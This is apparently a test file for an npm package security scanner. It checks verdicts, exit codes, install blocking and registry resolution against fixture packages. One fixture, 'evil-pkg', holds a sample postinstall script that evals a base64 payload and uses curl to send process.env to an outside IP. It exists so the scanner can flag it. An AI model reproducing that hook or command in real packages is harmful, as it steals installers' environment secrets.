import assert from 'node:assert/strict';
import { existsSync } from 'node:fs';
import { rm } from 'node:fs/promises';
import { after, before, describe, it } from 'node:test';
import { main } from '../src/cli.ts';
import { xrayPackage } from '../src/index.ts';
import { startRegistry } from './helpers.ts';
import type { RegistryPackageSpec } from './helpers.ts';

const REPO = { type: 'git', url: 'https://github.com/example/demo.git' };
const BENIGN_JS = "const fs = require('fs');\nmodule.exports = () => fs.readFileSync(__filename, 'utf8');\n";
const EVIL_SETUP = [
  "const { exec } = require('child_process');",
  "const payload = Buffer.from('ZXZhbChwcm9jZXNzKSB9', 'base64').toString();",
  'eval(payload);',
  "exec('curl https://185.220.1.1/exfil -d ' + JSON.stringify(process.env));",
].join('\n');

const PACKAGES: Record<string, RegistryPackageSpec> = {
  'benign-pkg': {
    versions: {
      '1.0.0': { files: { 'index.js': BENIGN_JS }, manifest: { main: 'index.js', scripts: { test: 'node --test' }, repository: REPO } },
    },
  },
  'evil-pkg': {
    versions: {
      '2.0.0': {
        files: { 'index.js': 'module.exports = 1;', 'setup.js': EVIL_SETUP },
        manifest: { main: 'index.js', scripts: { postinstall: 'node setup.js' }, repository: REPO },
      },
    },
  },
  'medium-pkg': {
    versions: {
      '1.0.0': {
        files: { 'index.js': 'const s = String.fromCharCode(104, 105);\nmodule.exports = s;\n' },
        manifest: { main: 'index.js', repository: REPO },
      },
    },
  },
  '@scope/scoped-pkg': {
    versions: {
      '1.2.3': { files: { 'index.js': BENIGN_JS }, manifest: { main: 'index.js', repository: REPO } },
    },
  },
  'tagged-pkg': {
    distTags: { latest: '1.0.0', beta: '2.0.0-beta.1' },
    versions: {
      '1.0.0': { files: { 'index.js': BENIGN_JS }, manifest: { main: 'index.js', repository: REPO } },
      '2.0.0-beta.1': { files: { 'index.js': BENIGN_JS }, manifest: { main: 'index.js', repository: REPO } },
    },
  },
  'corrupt-pkg': {
    corrupt: ['corrupt-pkg@1.0.0'],
    versions: {
      '1.0.0': { files: { 'index.js': BENIGN_JS }, manifest: { main: 'index.js', repository: REPO } },
    },
  },
};

let registryUrl = '';
let closeRegistry: () => Promise<void> = async () => undefined;

before(async () => {
  const reg = await startRegistry(PACKAGES);
  registryUrl = reg.url;
  closeRegistry = reg.close;
});
after(async () => {
  await closeRegistry();
});

function makeIo(overrides: { confirm?: (q: string) => Promise<boolean>; install?: (s: string) => Promise<void> } = {}) {
  const outText: string[] = [];
  const errText: string[] = [];
  const questions: string[] = [];
  const installs: string[] = [];
  return {
    outText,
    errText,
    questions,
    installs,
    io: {
      stdout: (s: string) => outText.push(s),
      stderr: (s: string) => errText.push(s),
      confirm: async (q: string) => {
        questions.push(q);
        return overrides.confirm ? overrides.confirm(q) : true;
      },
      install: async (spec: string) => {
        installs.push(spec);
        if (overrides.install) await overrides.install(spec);
      },
    },
  };
}

const withRegistry = (args: string[]): string[] => [...args, '--registry', registryUrl];

describe('CLI scanning + exit codes', () => {
  it('benign package: exit 0, SAFE verdict, no findings', async () => {
    const { io, outText } = makeIo();
    const code = await main(withRegistry(['benign-pkg']), io);
    assert.equal(code, 0);
    const out = outText.join('');
    assert.match(out, /benign-pkg@1\.0\.0/);
    assert.match(out, /No findings\./);
    assert.match(out, /Risk score: 0\/100 — SAFE/);
  });

  it('evil package: exit 1 by default, hooks and CRITICAL findings printed', async () => {
    const { io, outText } = makeIo();
    const code = await main(withRegistry(['evil-pkg']), io);
    assert.equal(code, 1);
    const out = outText.join('');
    assert.match(out, /postinstall: node setup\.js/);
    assert.match(out, /CRITICAL/);
    assert.match(out, /setup\.js:\d+:\d+/);
    assert.match(out, /Risk score: \d+\/100 — CRITICAL/);
  });

  it('--json emits a single report object with findings intact', async () => {
    const benign = makeIo();
    assert.equal(await main(withRegistry(['benign-pkg', '--json']), benign.io), 0);
    const parsed = JSON.parse(benign.outText.join(''));
    assert.equal(parsed.name, 'benign-pkg');
    assert.equal(parsed.verdict, 'SAFE');
    assert.deepEqual(parsed.findings, []);

    const evil = makeIo();
    assert.equal(await main(withRegistry(['evil-pkg', '--json']), evil.io), 1);
    const parsedEvil = JSON.parse(evil.outText.join(''));
    assert.equal(parsedEvil.verdict, 'CRITICAL');
    assert.ok(parsedEvil.findings.some((f: { rule: string }) => f.rule === 'eval'));
  });

  it('MEDIUM-only package exits 0 by default and 1 with --strict', async () => {
    const relaxed = makeIo();
    assert.equal(await main(withRegistry(['medium-pkg']), relaxed.io), 0);
    assert.match(relaxed.outText.join(''), /charcode-assembly/);

    const strict = makeIo();
    assert.equal(await main(withRegistry(['medium-pkg', '--strict']), strict.io), 1);
  });

  it('scans multiple packages in one run and aggregates the worst exit code', async () => {
    const { io, outText } = makeIo();
    const code = await main(withRegistry(['benign-pkg', 'evil-pkg']), io);
    assert.equal(code, 1);
    const out = outText.join('');
    assert.match(out, /benign-pkg@1\.0\.0/);
    assert.match(out, /evil-pkg@2\.0\.0/);
  });

  it('unknown package yields exit 2 and an error line', async () => {
    const { io, outText, errText } = makeIo();
    const code = await main(withRegistry(['no-such-pkg']), io);
    assert.equal(code, 2);
    assert.match(errText.join(''), /failed to scan no-such-pkg/);
    assert.equal(outText.join(''), '');
  });
});

describe('CLI --install gate', () => {
  it('prompts and installs below threshold when confirmed', async () => {
    const { io, questions, installs, outText } = makeIo({ confirm: async () => true });
    const code = await main(withRegistry(['benign-pkg', '--install']), io);
    assert.equal(code, 0);
    assert.deepEqual(questions, ['[y/N] Run npm install benign-pkg? ']);
    assert.deepEqual(installs, ['benign-pkg']);
    assert.match(outText.join(''), /Installed benign-pkg\./);
  });

  it('declined prompt does not install', async () => {
    const { io, installs } = makeIo({ confirm: async () => false });
    const code = await main(withRegistry(['benign-pkg', '-i']), io);
    assert.equal(code, 0);
    assert.deepEqual(installs, []);
  });

  it('CRITICAL verdicts are blocked even when the user would confirm', async () => {
    const { io, questions, installs, outText } = makeIo({ confirm: async () => true });
    const code = await main(withRegistry(['evil-pkg', '--install']), io);
    assert.equal(code, 1);
    assert.deepEqual(questions, []); // never even prompted
    assert.deepEqual(installs, []);
    assert.match(outText.join(''), /Blocked: evil-pkg/);
  });

  it('score >= --threshold blocks installation', async () => {
    const { io, installs, outText } = makeIo({ confirm: async () => true });
    const code = await main(withRegistry(['benign-pkg', '--install', '--threshold', '0']), io);
    assert.equal(code, 1);
    assert.deepEqual(installs, []);
    assert.match(outText.join(''), /Blocked: benign-pkg/);
  });
});

describe('CLI usage handling', () => {
  it('--help and --version exit 0; no args and bad flags exit 2', async () => {
    const help = makeIo();
    assert.equal(await main(['--help'], help.io), 0);
    assert.match(help.outText.join(''), /Usage: pkg-xray/);

    const ver = makeIo();
    assert.equal(await main(['--version'], ver.io), 0);
    assert.match(ver.outText.join(''), /pkg-xray-scan 0\.0\.1/);

    const none = makeIo();
    assert.equal(await main([], none.io), 2);
    assert.match(none.errText.join(''), /Usage: pkg-xray/);

    const bad = makeIo();
    assert.equal(await main(['--nope', 'benign-pkg'], bad.io), 2);
  });
});

describe('xrayPackage programmatic API (local registry)', () => {
  it('resolves scoped names and semver ranges', async () => {
    const report = await xrayPackage('@scope/scoped-pkg@^1.0.0', { registry: registryUrl });
    assert.equal(report.name, '@scope/scoped-pkg');
    assert.equal(report.version, '1.2.3');
    assert.equal(report.verdict, 'SAFE');
    assert.deepEqual(report.hooks, {});
  });

  it('resolves dist-tags', async () => {
    const report = await xrayPackage('tagged-pkg@beta', { registry: registryUrl });
    assert.equal(report.version, '2.0.0-beta.1');
  });

  it('rejects tarballs whose bytes fail integrity verification', async () => {
    await assert.rejects(xrayPackage('corrupt-pkg', { registry: registryUrl }), /integrity mismatch/);
  });

  it('rejects unknown packages from the registry', async () => {
    await assert.rejects(xrayPackage('no-such-pkg', { registry: registryUrl }), /registry request failed \(404\)/);
  });

  it('keepTemp preserves the extraction dir; default cleans it up', async () => {
    const kept = await xrayPackage('benign-pkg', { registry: registryUrl, keepTemp: true });
    assert.ok(kept.tempDir);
    assert.equal(existsSync(kept.tempDir), true);
    assert.equal(existsSync(`${kept.tempDir}/index.js`), true);
    await rm(kept.tempDir, { recursive: true, force: true });

    const cleaned = await xrayPackage('benign-pkg', { registry: registryUrl });
    assert.equal(cleaned.tempDir, undefined);
  });
});
